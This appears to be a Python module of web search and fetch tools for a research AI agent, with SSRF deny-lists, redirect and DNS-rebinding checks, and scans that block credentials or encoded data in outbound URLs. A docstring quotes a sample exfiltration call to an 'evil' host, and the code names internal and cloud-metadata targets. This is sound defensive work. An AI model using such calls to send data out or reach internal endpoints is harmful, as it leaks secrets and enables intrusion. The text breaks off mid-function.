"""Lightweight web-search + web-fetch primitives for the KIT agent.

When a user's project pulls in an external library (BoTorch, Ax, SMAC,
DEAP), the agent needs to look up API specifics that aren't in the
indexed DELFIN docs. These helpers provide just enough capability for
that workflow without requiring API keys:

* :func:`web_search` queries DuckDuckGo's HTML endpoint and parses
  the result list (title + URL + snippet). DDG is used because it
  doesn't require auth and respects the "/html/" interface.
* :func:`web_fetch` downloads a single URL and returns plain-text
  content (headers, scripts and styles stripped). For HTML, a basic
  tag-strip yields readable text; PDFs and binary content are
  rejected so the agent doesn't get base64 garbage in chat.

A network deny-list keeps the tools off internal / metadata
endpoints. Both functions cap response size and timeout to avoid
runaway downloads.

These tools intentionally do NOT import any third-party packages
beyond the stdlib + ``urllib`` so they work in the bare DELFIN
install (no extra ``requests`` / ``beautifulsoup4`` dependency).
"""

from __future__ import annotations

import contextvars
import copy
import functools
import html as _html
import http.client
import ipaddress
import json
import math
import os
import re
import socket
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass

# Browser-shaped, and still says who is calling. The shape is the part that
# matters: measured 2026-08-28 against html.duckduckgo.com, same host, same
# minute, same query --
#
#   Mozilla/5.0 (DELFIN-KIT-agent; +https://kit.edu)      HTTP 202,  0 results
#   Mozilla/5.0 (X11 …) Chrome/124 … DELFIN/1.0           HTTP 200, 10 results
#   Mozilla/5.0 (X11 …) Chrome/124 …                      HTTP 200, 10 results
#   Mozilla/5.0 (X11 …) Firefox/127.0                     HTTP 202,  0 results
#
# So the 202 was never the network and never the endpoint -- it was this
# string. The code here used to say "measured on this host, every real query
# comes back that way", which was true and misattributed: every query WITH
# OUR AGENT came back that way. The DELFIN token is kept because a search
# tool that hides who it is would be the wrong trade for a fix that does not
# need it.
_USER_AGENT = (
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/124.0 Safari/537.36 DELFIN/1.0 (+https://kit.edu)"
)
# The keyless indexes are APIs with a published User-Agent policy
# (Wikimedia: name/version plus a way to reach whoever runs the tool;
# OpenAlex asks the same). They are told plainly which tool is calling and
# where it lives; DuckDuckGo keeps the browser shape measured above.
_TOOL_USER_AGENT = "DELFIN/1.0 (https://github.com/ComPlat/DELFIN) Python-urllib"


def _user_agent_for(url: str) -> str:
    host = (urllib.parse.urlparse(url).hostname or "").lower()
    if host == "api.openalex.org" or host.endswith(
            (".wikipedia.org", ".wikimedia.org")):
        return _TOOL_USER_AGENT
    return _USER_AGENT
_MAX_BYTES = 1_000_000           # 1 MB cap
_DEFAULT_TIMEOUT_S = 15
_BLOCKED_HOST_PATTERNS = (
    re.compile(r"^localhost$", re.I),
    re.compile(r"^127\."),
    re.compile(r"^0\.0\.0\.0$"),
    re.compile(r"^169\.254\."),       # link-local (cloud metadata)
    re.compile(r"^10\."),
    re.compile(r"^192\.168\."),
    re.compile(r"^172\.(1[6-9]|2\d|3[0-1])\."),
    re.compile(r".*\.internal$", re.I),
    re.compile(r".*\.local$", re.I),
)


@dataclass
class SearchHit:
    title: str
    url: str
    snippet: str


# Carrier-grade NAT space is not ``is_private`` in Python 3.13, and cluster
# and VPN internals live there.
_CGNAT_NET = ipaddress.ip_network("100.64.0.0/10")
# A lookup URL has no business carrying this much data.
_MAX_QUERY_CHARS = 2000


class _HeldValues(list):
    """The held credential values, and ``problem``: why the list may be
    incomplete -- "" when every store was read, ``"store"`` when a store
    exists and could not be read, else the type of the error the lookup
    raised.

    A list, because the value consumers (``scrub_secrets``, the OTLP
    export, the bug report, the lander) and every test that injects a
    credential through :func:`_known_secret_values` use it as one; with the
    reason attached, because a bare empty list was both "nothing is held"
    and "could not look". The reason was a process-global set by whichever
    lookup ran last, and the completeness a second store read (review
    2026-12-06); ``held_secret_values_complete`` returns both at once.
    """

    problem = ""


def _known_secret_values() -> list[str]:
    """The values of every credential DELFIN holds (file, keyring and
    well-known env), for an exact-match egress check and for scrub_secrets
    on every tool result. Never raises; short values ignored.

    The single seam for the VALUES: a test that injects a credential
    replaces this one function (a plain list then reads as complete). The
    list carries why it may be incomplete (``_HeldValues.problem``), from
    the same single read of the stores.
    """
    out = _HeldValues()
    try:
        from .credentials import _WELL_KNOWN_KEYS, held_secret_values_complete
        held, complete = held_secret_values_complete()
        if not complete:
            out.problem = "store"
        for val in held:
            if isinstance(val, str) and len(val) >= 12:
                out.append(val)
        for name in _WELL_KNOWN_KEYS:
            val = os.environ.get(name, "")
            if len(val) >= 12:
                out.append(val)
    except Exception as exc:
        # Not best-effort: the caller's verdict is what leaves the machine.
        out.problem = type(exc).__name__
    return out


def _unchecked_reason(problem: str) -> str:
    """The refusal for a held-value lookup that did not complete."""
    if problem == "store":
        return ("a credential store exists and could not be read, so this "
                "cannot be checked against the credentials DELFIN holds "
                "(repair or remove ~/.delfin/credentials.json)")
    return (f"the lookup of the credentials DELFIN holds failed ({problem}), "
            "so this cannot be checked against them")


def outbound_secret_reason(text: str) -> str | None:
    """Why ``text`` must not leave the machine (a URL or a search query), or None.

    Security review 2026-09-16: web_fetch and web_search sent whatever the
    model put into them -- web_fetch("https://evil/?d=<a workspace file>")
    went straight out, and a search query reaches up to five third parties.
    Refused: a credential DELFIN holds (exact value, also URL-encoded), any
    shape the output guard redacts (API keys, tokens, private keys,
    password assignments, passwords in URLs), and a query too long to be a
    lookup.

    Also refused: anything at all while a credential store EXISTS and
    cannot be read. The exact pass is the only one that can catch a key
    with no shape, so a store it could not read leaves this function
    unable to say the text is free of credentials -- and this text is
    leaving the machine, where a wrong answer cannot be taken back. A
    store that is merely absent is a complete answer and refuses nothing.
    The reason names the repair, because the state is abnormal and the
    person can end it.
    """
    raw = str(text or "")
    try:
        decoded = urllib.parse.unquote_plus(raw)
    except Exception:
        decoded = raw
    held = _known_secret_values()
    for secret in held:
        if secret in raw or secret in decoded:
            return "it contains a credential DELFIN holds"
    problem = getattr(held, "problem", "")
    if problem:
        return _unchecked_reason(problem)
    try:
        from .output_guard import _redact_secrets
        findings: list = []
        failed: list = []
        _redact_secrets(decoded, findings, failed=failed)
        if findings:
            return "it contains something shaped like a secret (key, token or password)"
        if failed:
            # A pass that raised examined nothing. Reporting "clean" would
            # send an unexamined class of secret off the machine.
            return ("its secret-shape scan did not finish ("
                    f"{', '.join(sorted(set(failed)))}), so this cannot be "
                    "checked against key, token and credential shapes")
    except Exception as exc:
        return (f"its secret-shape scan could not run "
                f"({type(exc).__name__}), so this cannot be checked against "
                "key, token and credential shapes")
    try:
        query = urllib.parse.urlparse(raw).query
    except Exception:
        # Not a decision: a URL whose query cannot be parsed carries no
        # over-long query, and every other pass above still ran.
        query = ""
    if len(query) > _MAX_QUERY_CHARS:
        return f"its query string is {len(query)} characters, too long to be a lookup"
    return None


#: Above this many characters a URL's query is data, not a lookup, for a
#: request nobody can be asked about (``url_payload_reason``).
_MAX_UNATTENDED_QUERY_CHARS = 256
_TOKEN_RE = re.compile(r"[A-Za-z0-9+/=_\-]{16,}")
_UUID_RE = re.compile(r"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-"
                      r"[0-9a-fA-F]{4}-[0-9a-fA-F]{12}")


def _entropy(text: str) -> float:
    counts: dict = {}
    for ch in text:
        counts[ch] = counts.get(ch, 0) + 1
    n = len(text)
    return -sum(c / n * math.log2(c / n) for c in counts.values())


def _random_token(text: str) -> str | None:
    """The first run of characters in ``text`` that looks like encoded
    data rather than words, or None.

    Encoded data: a hex run of 16+ characters with a digit and a letter
    (a hash, a hex dump), a UUID, or a token of 16+ characters whose
    longest piece between ``-_.`` is 12+ characters, with Shannon entropy
    of at least 3.3 bits per character and either digits that alternate
    with letters four or more times, five or more case changes together
    with a digit or ``+/`` (base64), or 16+ letters with fewer than one
    vowel in five (base32-like).

    Calibrated (2026-11-13) on 3000 random samples per encoding and 31
    tokens that real documentation and literature URLs carry (method
    names such as ``B3LYP-D3BJ-def2-TZVP``, DOIs, wheel tags, CamelCase
    identifiers): no false positive; missed 0.4% of 16-hex markers, 0% of
    UUIDs, 2% of base64, 12% of URL-safe base64 and a third of base32.
    Data spelled as words is not seen; this is a bound on what an
    unattended URL carries unnoticed, not a proof that it carries nothing.
    Rejected: an entropy threshold alone (method names and wheel tags
    score as high as short base64)."""
    for tok in _TOKEN_RE.findall(text or ""):
        core = tok.strip("=-_")
        if len(core) < 16:
            continue
        for run in re.findall(r"[0-9a-fA-F]{16,}", core):
            if re.search(r"\d", run) and re.search(r"[a-fA-F]", run):
                return tok
        if _UUID_RE.search(core):
            return tok
        if max(len(p) for p in re.split(r"[-_.]", core)) < 12:
            continue
        if _entropy(core) < 3.3:
            continue
        kinds = ["d" if c.isdigit() else "a" if c.isalpha() else "o" for c in core]
        flips = sum(1 for a, b in zip(kinds, kinds[1:])
                    if a != b and "o" not in (a, b))
        if re.search(r"\d", core) and flips >= 4:
            return tok
        case_flips = sum(1 for a, b in zip(core, core[1:])
                         if a.isalpha() and b.isalpha()
                         and a.islower() != b.islower())
        if case_flips >= 5 and re.search(r"[\d+/]", core):
            return tok
        letters = [c for c in core.lower() if c.isalpha()]
        if len(letters) >= 16 and sum(c in "aeiouy" for c in letters) < 0.2 * len(letters):
            return tok
    return None


def url_payload_reason(url: str) -> str | None:
    """Why ``url`` carries data rather than a lookup, or None.

    Input: an http(s) URL a request nobody can be asked about would send.
    Looked at: the query (decoded) and the host name's labels; the
    fragment is never sent and is ignored. Data: a query longer than
    ``_MAX_UNATTENDED_QUERY_CHARS`` characters, or a run that looks like
    encoded data (``_random_token``). The path is not looked at: commit
    hashes and identifiers are ordinary there, and the host decision
    (``egress_proxy``) already limits whom an unattended path reaches.
    """
    try:
        parts = urllib.parse.urlsplit(str(url or ""))
    except ValueError:
        return "it is not a URL that can be read"
    query = parts.query or ""
    if len(query) > _MAX_UNATTENDED_QUERY_CHARS:
        return (f"its query string is {len(query)} characters, more than a "
                f"lookup needs ({_MAX_UNATTENDED_QUERY_CHARS})")
    try:
        decoded = urllib.parse.unquote_plus(query)
    except Exception:
        decoded = query
    tok = _random_token(decoded)
    if tok:
        return f"its query carries a run that looks like encoded data ({tok[:12]}...)"
    for label in (parts.hostname or "").split("."):
        tok = _random_token(label)
        if tok:
            return f"its host name carries a run that looks like encoded data ({tok[:12]}...)"
    return None


def text_payload_reason(text: str) -> str | None:
    """``url_payload_reason`` for a search query: a run that looks like
    encoded data, or None."""
    tok = _random_token(str(text or ""))
    if tok:
        return f"it carries a run that looks like encoded data ({tok[:12]}...)"
    return None


def _check_url(url: str) -> str | None:
    """Return an error string if the URL is forbidden, else None."""
    why = outbound_secret_reason(url)
    if why:
        return (f"refused to send this URL: {why}. Nothing was sent; "
                "remove the data from the URL")
    try:
        parsed = urllib.parse.urlparse(url)
    except Exception as exc:
        return f"invalid URL: {exc}"
    if parsed.scheme not in ("http", "https"):
        return f"only http(s) URLs are supported (got {parsed.scheme!r})"
    host = (parsed.hostname or "").strip()
    if not host:
        return "URL has no host component"
    for pat in _BLOCKED_HOST_PATTERNS:
        if pat.match(host):
            return (
                f"host {host!r} is on the network deny-list "
                "(localhost / RFC1918 / cloud metadata / *.internal)"
            )
    # Resolve and check the IP too, so DNS rebinding doesn't slip
    # past the hostname pattern check.
    try:
        for af, _, _, _, sockaddr in socket.getaddrinfo(host, None):
            ip_str = sockaddr[0]
            try:
                ip = ipaddress.ip_address(ip_str)
            except ValueError:
                continue
            if ip.is_loopback or ip.is_link_local or ip.is_private \
                    or ip.is_multicast or ip.is_reserved or ip.is_unspecified \
                    or ip in _CGNAT_NET:
                return (
                    f"resolved IP {ip_str} for host {host!r} is "
                    "private/loopback/link-local — refused"
                )
    except socket.gaierror as exc:
        return f"DNS lookup failed: {exc}"
    return None


#: Set by the caller for the length of one fetch: ``gate(url)`` returns why
#: a redirect target must not be followed, or None. The agent's executor
#: sets the session's egress decision here (api_client._web_egress_refusal)
#: so a hop gets the host decision and the payload check the first URL got;
#: unset, a hop gets the address checks only.
REDIRECT_GATE: contextvars.ContextVar = contextvars.ContextVar(
    "delfin_web_redirect_gate", default=None)


class _GuardedRedirectHandler(urllib.request.HTTPRedirectHandler):
    """Re-validate every redirect target: the caller's egress decision
    (``REDIRECT_GATE``) first, before the name is resolved, then
    _check_url. Without the address check a public URL could 3xx-redirect
    to http://169.254.169.254/… (cloud metadata) or http://127.0.0.1/… —
    SSRF that defeats the initial host/IP deny-list. Without the egress
    decision a known host's open redirect, or a URL shortener, carried
    what the first URL's path held to an unknown host."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        gate = REDIRECT_GATE.get()
        if gate is not None:
            try:
                why = gate(newurl)
            except Exception as exc:
                why = f"the egress decision failed ({exc})"
            if why:
                raise urllib.error.HTTPError(
                    newurl, code, f"blocked redirect target: {why}", headers, fp)
        err = _check_url(newurl)
        if err is not None:
            raise urllib.error.HTTPError(
                newurl, code, f"blocked redirect target: {err}", headers, fp)
        return super().redirect_request(req, fp, code, msg, headers, newurl)


def _ip_refusal(ip_str: str, host: str) -> str | None:
    try:
        ip = ipaddress.ip_address(ip_str.split("%", 1)[0])
    except ValueError:
        return f"unparseable address {ip_str!r} for host {host!r}"
    if getattr(ip, "ipv4_mapped", None) is not None:
        ip = ip.ipv4_mapped
    if ip.is_loopback or ip.is_link_local or ip.is_private \
            or ip.is_multicast or ip.is_reserved or ip.is_unspecified \
            or ip in _CGNAT_NET:
        return (f"resolved IP {ip_str} for host {host!r} is "
                "private/loopback/link-local — refused")
    return None


def _checked_create_connection(address, timeout=socket._GLOBAL_DEFAULT_TIMEOUT,
                               source_address=None, **_kw):
    """``socket.create_connection`` that connects only to an address it has
    just checked.

    ``_check_url`` resolved the name and urllib resolved it again to
    connect: a name that answers with a public address the first time and
    127.0.0.1 or the cloud metadata address the second (DNS rebinding)
    passed the check and reached the private one. Here the name is resolved
    once, each address is checked, and the socket goes to that address."""
    host, port = address
    last: BaseException | None = None
    refusal = ""
    for af, socktype, proto, _canon, sockaddr in socket.getaddrinfo(
            host, port, 0, socket.SOCK_STREAM):
        why = _ip_refusal(str(sockaddr[0]), str(host))
        if why:
            refusal = why
            continue
        sock = None
        try:
            sock = socket.socket(af, socktype, proto)
            if timeout is not socket._GLOBAL_DEFAULT_TIMEOUT:
                sock.settimeout(timeout)
            if source_address:
                sock.bind(source_address)
            sock.connect(sockaddr)
            return sock
        except OSError as exc:
            last = exc
            if sock is not None:
                sock.close()
    if refusal:
        raise OSError(f"refused: {refusal}")
    raise last if last is not None else OSError(f"no address for {host!r}")


class _CheckedHTTPConnection(http.client.HTTPConnection):
    def __init__(self, *a, **kw):
        super().__init__(*a, **kw)
        self._create_connection = _checked_create_connection


class _CheckedHTTPSConnection(http.client.HTTPSConnection):
    def __init__(self, *a, **kw):
        super().__init__(*a, **kw)
        self._create_connection = _checked_create_connection


class _CheckedHTTPHandler(urllib.request.HTTPHandler):
    def http_open(self, req):
        # Through a configured proxy the connection goes to the proxy, which
        # resolves the name itself; the URL was still checked beforehand.
        cls = http.client.HTTPConnection if req.has_proxy() else _CheckedHTTPConnection
        return self.do_open(cls, req)


class _CheckedHTTPSHandler(urllib.request.HTTPSHandler):
    def https_open(self, req):
        cls = (http.client.HTTPSConnection if getattr(req, "_tunnel_host", None)
               else _CheckedHTTPSConnection)
        return self.do_open(cls, req, context=self._context)


_GUARDED_OPENER = None


def _guarded_opener():
    global _GUARDED_OPENER
    if _GUARDED_OPENER is None:
        _GUARDED_OPENER = urllib.request.build_opener(
            _GuardedRedirectHandler(), _CheckedHTTPHandler(),
            _CheckedHTTPSHandler())
    return _GUARDED_OPENER


def _fetch_bytes(url: str, timeout_s: int,
                 want_status: bool = False, headers: dict | None = None):
    """GET a URL with a strict cap. Returns (body, content_type).

    With ``want_status`` the HTTP status comes along as a third element:
    a search endpoint answering 202 has served a challenge page, not an
    empty result set, and the caller has to be able to tell those apart.
    ``headers`` are added to the request (a keyed engine's token).
    """
    req = urllib.request.Request(
        url, headers={"User-Agent": _user_agent_for(url), "Accept": "text/html,*/*",
                      **(headers or {})}
    )
    # Use the redirect-guarding opener so each hop is re-checked against the
    # deny-list (the initial URL is already validated by the caller).
    with _guarded_opener().open(req, timeout=timeout_s) as resp:
        ctype = resp.headers.get("Content-Type", "")
        body = resp.read(_MAX_BYTES + 1)
        status = int(getattr(resp, "status", 0) or getattr(resp, "code", 0) or 0)
    if want_status:
        return body, ctype, status
    return body, ctype


def _fetch_index(url: str, timeout_s: float):
    """GET a documentation search index (up to a few MB of JSON): the same
    URL and redirect checks as ``_fetch_bytes``, with a cap that fits a
    manual's index instead of a page. Returns (body, content_type)."""
    err = _check_url(url)
    if err:
        raise urllib.error.URLError(err)
    req = urllib.request.Request(url, headers={"User-Agent": _user_agent_for(url),
                                               "Accept": "*/*"})
    with _guarded_opener().open(req, timeout=timeout_s) as resp:
        return resp.read(_INDEX_MAX_BYTES + 1), resp.headers.get("Content-Type", "")


_INDEX_MAX_BYTES = 8 * 1024 * 1024


def _html_to_text(body: bytes) -> str:
    """Minimal HTML → plain text. Drops <script>/<style> and tags."""
    try:
        text = body.decode("utf-8", errors="replace")
    except Exception:  # best-effort: the body of a fetch that already succeeded; an empty page cannot pass a gate
        return ""
    # Strip script + style first (their contents are not user-readable).
    #
    # The end tag is matched as </script\s*> because HTML permits whitespace
    # before the ">", and a page closing with "</script >" would otherwise
    # slip past: the block would stay, the generic tag rule below would remove
    # only the two tags around it, and the script body would arrive in the
    # answer as prose. An unclosed <script> is treated the same way and runs
    # to the end of the document, which is what a browser does with it.
    text = re.sub(r"<script[^>]*>.*?(?:</script\s*>|\Z)", " ", text,
                  flags=re.DOTALL | re.IGNORECASE)
    text = re.sub(r"<style[^>]*>.*?(?:</style\s*>|\Z)", " ", text,
                  flags=re.DOTALL | re.IGNORECASE)
    # Tags → space (don't merge adjacent words across tag boundaries).
    text = re.sub(r"<[^>]+>", " ", text)
    text = _html.unescape(text)
    # Collapse whitespace runs but preserve line breaks for readability.
    text = re.sub(r"[ \t]+", " ", text)
    text = re.sub(r"\n[ \t]+", "\n", text)
    text = re.sub(r"\n{3,}", "\n\n", text)
    return text.strip()


#: How an in-page anchor is written in HTML: an id (or a legacy ``name``
#: anchor) whose value ends at the quote. The trailing quote matters --
#: ``#id57`` must not match ``id="id570"``, and on a Sphinx manual page every
#: section carries an ``id`` of exactly this shape.
#:
#: The LEADING boundary matters just as much, and was missing: a plain
#: ``id="{frag}"`` also matches ``data-id="{frag}"``, so a page that puts the
#: same slug on a wrapper element and on the heading cut at the wrapper -- the
#: decoy before the section the link names (measured 2026-12-06 on a page with
#: ``<div data-id='keyword-list'>`` before ``<h2 id='keyword-list'>``: the
#: section began at the div). ``(?<![-\w])`` is what tells those apart, and a
#: real id is still matched whether it is the first attribute or not.
_ANCHOR_FORMS = (
    'id="{frag}"', "id='{frag}'",
    '<a name="{frag}"', "<a name='{frag}'",
)
#: Matched with the leading boundary applied, so ``data-id`` cannot pass.
_ANCHOR_BOUNDARY = re.compile(r"(?<![-\w])")


def _section_start(html_text: str, fragment: str) -> int:
    """Where in *html_text* the in-page anchor *fragment* begins, or -1.

    The whole point of a documentation link like ``…/tddft.html#id57`` is the
    section it names. The page is cut at that anchor before the HTML is
    reduced to text, so the section's own words are what the 50,000-character
    bound then keeps -- on the ORCA manual's TD-DFT page the ``%tddft``
    keyword table sits at character 107,946 of 111,588, so reading from the
    top returned none of it.

    The fragment is searched for AS WRITTEN. It used to go through
    ``re.escape`` first and then into a plain ``str.find``, so every anchor
    with a hyphen or a dot was searched as ``keyword\\-list`` /
    ``sec\\.2`` -- a string no page contains. Measured 2026-12-05 through
    ``web_fetch``: ``#tddft-and-related-methods``, ``#keyword-list`` and
    ``#sec.2`` all came back ``section=False`` (the whole page), and only the
    purely alphanumeric ``#id57`` worked. Sphinx ids are mostly such slugs, so
    the section link was decoration on nearly every real manual page. Escaping
    is not needed here at all: the forms below are literal substrings, and
    the closing quote in each one is what keeps ``#id57`` off ``id="id570"``.
    """
    frag = urllib.parse.unquote(fragment or "").strip()
    if not frag:
        return -1
    best = -1
    for form in _ANCHOR_FORMS:
        needle = form.format(frag=frag)
        at = html_text.find(needle)
        # A match that a word character or a hyphen runs into is a DIFFERENT
        # attribute: ``data-id="x"`` ends in ``id="x"`` and is not the anchor.
        # Every candidate is checked, not only the first, so a decoy earlier
        # on the page cannot stand in for the real heading.
        while at != -1 and html_text[max(0, at - 1):at] and not _ANCHOR_BOUNDARY.match(
                html_text, at):
            at = html_text.find(needle, at + 1)
        if at != -1 and (best == -1 or at < best):
            best = at
    return best


def _from_section(body: bytes, fragment: str) -> tuple[bytes, bool | None]:
    """*body* from its in-page anchor on, and whether the anchor was found.

    ``None`` when the document could not be decoded as text at all (the
    caller then reduces the whole body, as before). The anchor of a section
    heading is on the heading itself, so the heading's text is kept; what is
    dropped is the part of the page above the section, which is what the
    character bound used to be spent on.
    """
    try:
        text = body.decode("utf-8", errors="replace")
    except Exception:
        return body, None
    at = _section_start(text, fragment)
    if at == -1:
        return body, False
    # Back up to the start of the tag holding the anchor, so the heading's
    # own markup stays consistent for the tag stripper.
    open_tag = text.rfind("<", 0, at)
    if open_tag != -1:
        at = open_tag
    return text[at:].encode("utf-8", errors="replace"), True


#: Content types that are text although they do not start with ``text/``:
#: JSON and XML, with their ``+json``/``+xml`` profiles. Refusing them sent
#: an agent asking PubChem's REST API (``application/json``) through a
#: third-party reader proxy for every value (2026-12-09).
_STRUCTURED_TEXT = re.compile(
    r"^application/(?:json|xml|x-ndjson|[\w.-]+\+(?:json|xml))(?:\s*;|\s*$)")

def web_fetch(url: str, *, timeout_s: int = _DEFAULT_TIMEOUT_S) -> dict:
    """Download a URL, return text + metadata.

    Returns ``{"url", "status", "content_type", "text", "truncated"}``
    on success or ``{"error": ...}`` on failure. ``text`` is plain
    text for HTML responses; binary content types yield an explanatory
    error rather than garbage.

    A URL with an in-page anchor (``page.html#section``) returns the text
    starting at that section, so a 111,588-character manual page does not
    spend its 50,000-character bound on the table of contents above the
    section the link named. ``section`` reports whether the anchor was
    found: ``True``, ``False`` (the page has no such anchor, so the whole
    page is read as before), or ``None`` when the URL had no anchor.
    """
    err = _check_url(url)
    if err:
        return {"error": err, "url": url}
    try:
        body, ctype = _fetch_bytes(url, timeout_s)
    except urllib.error.HTTPError as exc:
        return {"error": f"HTTP {exc.code}: {exc.reason}", "url": url}
    except urllib.error.URLError as exc:
        return {"error": f"network error: {exc.reason}", "url": url}
    except Exception as exc:
        return {"error": f"fetch failed: {exc}", "url": url}

    truncated = len(body) > _MAX_BYTES
    if truncated:
        body = body[:_MAX_BYTES]
    # The size the caller is told about stays what it always was: the bytes
    # this call holds, capped at ``_MAX_BYTES``. Cutting the body at its
    # section must not make a page look smaller than it was fetched.
    fetched_bytes = len(body)
    ctype_lower = ctype.lower()
    section: bool | None = None
    if "text/html" in ctype_lower or "application/xhtml" in ctype_lower:
        fragment = urllib.parse.urlparse(url).fragment
        if fragment:
            body, section = _from_section(body, fragment)
        text = _html_to_text(body)
    elif ctype_lower.startswith("text/") or _STRUCTURED_TEXT.search(ctype_lower):
        fragment = urllib.parse.urlparse(url).fragment
        if fragment:
            body, section = _from_section(body, fragment)
        text = body.decode("utf-8", errors="replace")
    else:
        return {
            "error": (
                f"unsupported content type {ctype!r}; web_fetch returns "
                "text only (HTML, text/*, JSON, XML). A PDF or other "
                "binary is not read here; for compound data and DOIs "
                "verify_source asks PubChem and Crossref directly."
            ),
            "url": url,
            "content_type": ctype,
        }
    if len(text) > 50_000:
        text = text[:50_000]
        truncated = True
    out = {
        "url": url,
        "status": "ok",
        "content_type": ctype,
        "text": text,
        "truncated": truncated,
        "bytes": fetched_bytes,
    }
    if section is not None:
        out["section"] = section
    return out


# ---------------------------------------------------------------------------
# One time limit per web_search
# ---------------------------------------------------------------------------
#
# A search is a chain: keyed engines, DuckDuckGo (with retries), its instant
# answers, then OpenAlex and three Wikipedia searches for the whole query and
# for up to two shorter ones. Each request alone is capped at ``timeout_s``;
# without a limit on the chain a slow index cost minutes (measured with a
# stub: 8 requests, 5.8 s at timeout_s=1). Every request of one search asks
# ``_request_timeout`` first and gets what is left of the search's limit.

#: The whole web_search call ends by this multiple of its ``timeout_s``.
_SEARCH_LIMIT_FACTOR = 2


@dataclass
class _SearchBudget:
    deadline: float
    limit_s: float
    reached: bool = False


_SEARCH_BUDGET: contextvars.ContextVar = contextvars.ContextVar(
    "delfin_web_search_budget", default=None)

#: A repeated query is answered from this cache instead of the engine
#: (measured: a repeated query sends 0 requests). Keyed on
#: ``(query, max_results)`` -- the two inputs that change what is asked;
#: ``timeout_s`` only changes how long the answer may take. Entries expire,
#: so a second ask after the TTL reaches the engine again. Only a WHOLE
#: answer is stored: a search that stopped at its time limit is not, because
#: handing that back for five minutes would answer a retry with less than the
#: retry could have found.
_QUERY_CACHE: dict[tuple[str, int], tuple[float, dict]] = {}
_QUERY_CACHE_TTL_S = 300.0
_CACHE_LOCK = threading.Lock()


def _request_timeout(timeout_s: float) -> float | None:
    """The timeout for the next request of the running search: *timeout_s*,
    or what is left of the search's time limit when that is less. None once
    the limit has passed -- the request is then not sent. Outside a search
    (a helper called on its own) it is *timeout_s* unchanged."""
    budget = _SEARCH_BUDGET.get()
    if budget is None:
        return timeout_s
    left = budget.deadline - time.monotonic()
    if left <= 0:
        budget.reached = True
        return None
    return min(timeout_s, left)


def _search_limit_reached() -> bool:
    budget = _SEARCH_BUDGET.get()
    return bool(budget and (budget.reached or time.monotonic() >= budget.deadline))


def _within_one_time_limit(search):
    """Run *search* under one limit of ``_SEARCH_LIMIT_FACTOR * timeout_s``
    for all of its requests."""
    @functools.wraps(search)
    def run(query: str, **kwargs):
        limit_s = _SEARCH_LIMIT_FACTOR * kwargs.get("timeout_s", _DEFAULT_TIMEOUT_S)
        token = _SEARCH_BUDGET.set(
            _SearchBudget(deadline=time.monotonic() + limit_s, limit_s=limit_s))
        try:
            return search(query, **kwargs)
        finally:
            _SEARCH_BUDGET.reset(token)
    return run


def _openalex_search(query: str, max_results: int, timeout_s: int,
                     accounting: dict | None = None) -> list[dict] | None:
    """Scholarly works from OpenAlex (key optional; mailto only if configured).

    Returns [{title, url, snippet, date, source}] or [] on any failure -- a
    fallback that raises is no fallback.

    The exception is RETURNED as ``None`` when *accounting* is given, and the
    failure is named in it. Before this, ``except Exception: return []`` made a
    source that could not be reached the same answer as one that found
    nothing, and the model was told "the literature has nothing" when OpenAlex
    had not been read at all. ``None`` is the in-band signal ``_index_source``
    turns into a named failure; the cheap paths of the fallback chain (a spent
    time limit) keep answering ``[]`` because those are decisions, not faults.
    """
    try:
        params = {
            "search": query, "per-page": max(1, min(int(max_results), 10)),
            "select": "title,doi,publication_year,primary_location,authorships"}
        # The contact address is the person's own, optional setting
        # (DELFIN_CONTACT_EMAIL / literature.contact_email), never a
        # built-in one; OpenAlex no longer requires it (terms 2026-11).
        try:
            from .scholarly_sources import contact_email
            mail = contact_email()
        except Exception:
            mail = ""
        if mail:
            params["mailto"] = mail
        url = "https://api.openalex.org/works?" + urllib.parse.urlencode(params)
        t = _request_timeout(timeout_s)
        if t is None:
            return []
        body = _fetch_bytes(url, t)[0]
        data = json.loads(body.decode("utf-8", errors="replace"))
    except Exception as exc:  # best-effort: one index in a chain whose caller reports its sources
        if accounting is not None:
            accounting.setdefault("sources_failed", {})["openalex"] = (
                _failure_kind(exc))
            return None
        return []
    hits: list[dict] = []
    for w in (data.get("results") or []):
        title = str(w.get("title") or "").strip()
        doi = str(w.get("doi") or "").strip()
        loc = w.get("primary_location") or {}
        landing = str(loc.get("landing_page_url") or "").strip()
        link = doi or landing
        if not title or not link.startswith(("http://", "https://")):
            continue
        venue = ((loc.get("source") or {}).get("display_name") or "").strip()
        year = w.get("publication_year") or ""
        authors = [((a.get("author") or {}).get("display_name") or "").strip()
                   for a in (w.get("authorships") or [])[:3]]
        authors = [a for a in authors if a]
        snippet = ", ".join(x for x in (", ".join(authors), venue, str(year)) if x)
        hit = {"title": title, "url": link, "snippet": snippet[:300],
               "source": "openalex"}
        # The year as its own field, not only as prose inside the snippet: a
        # model quoting a work must be able to tell a 2018 paper from a 2024
        # one without parsing a citation line. Absent when OpenAlex states
        # none -- a filled-in "unknown" would be an invention.
        if str(year).strip():
            hit["date"] = str(year).strip()
        hits.append(hit)
    return hits


def _wikipedia_fulltext(query: str, lang: str, max_results: int,
                        timeout_s: int,
                        accounting: dict | None = None) -> list[dict] | None:
    """Articles whose TEXT matches, from one Wikipedia's search API.

    The opensearch below matches title prefixes only: "Chemotion ELN" finds
    nothing there, while the full-text search finds the article that lists
    Chemotion (measured from the Pi, 2026-12-04).

    Returns ``None`` on failure when *accounting* is given (the failure named
    in it), [] when the answer was simply empty."""
    try:
        url = f"https://{lang}.wikipedia.org/w/api.php?" + urllib.parse.urlencode({
            "action": "query", "list": "search", "srsearch": query,
            "srlimit": max(1, min(int(max_results), 10)), "srprop": "snippet",
            "format": "json"})
        t = _request_timeout(timeout_s)
        if t is None:
            return []
        body = _fetch_bytes(url, t)[0]
        found = json.loads(body.decode("utf-8", errors="replace"))["query"]["search"]
    except Exception as exc:  # best-effort: one source of the same chain
        if accounting is not None:
            accounting.setdefault("sources_failed", {})["wikipedia"] = (
                _failure_kind(exc))
            return None
        return []
    hits: list[dict] = []
    for item in found if isinstance(found, list) else []:
        title = str((item or {}).get("title") or "").strip()
        if not title:
            continue
        snippet = _html.unescape(re.sub(r"<[^>]+>", "", str(item.get("snippet") or "")))
        hits.append({
            "title": title,
            "url": f"https://{lang}.wikipedia.org/wiki/"
                   + urllib.parse.quote(title.replace(" ", "_")),
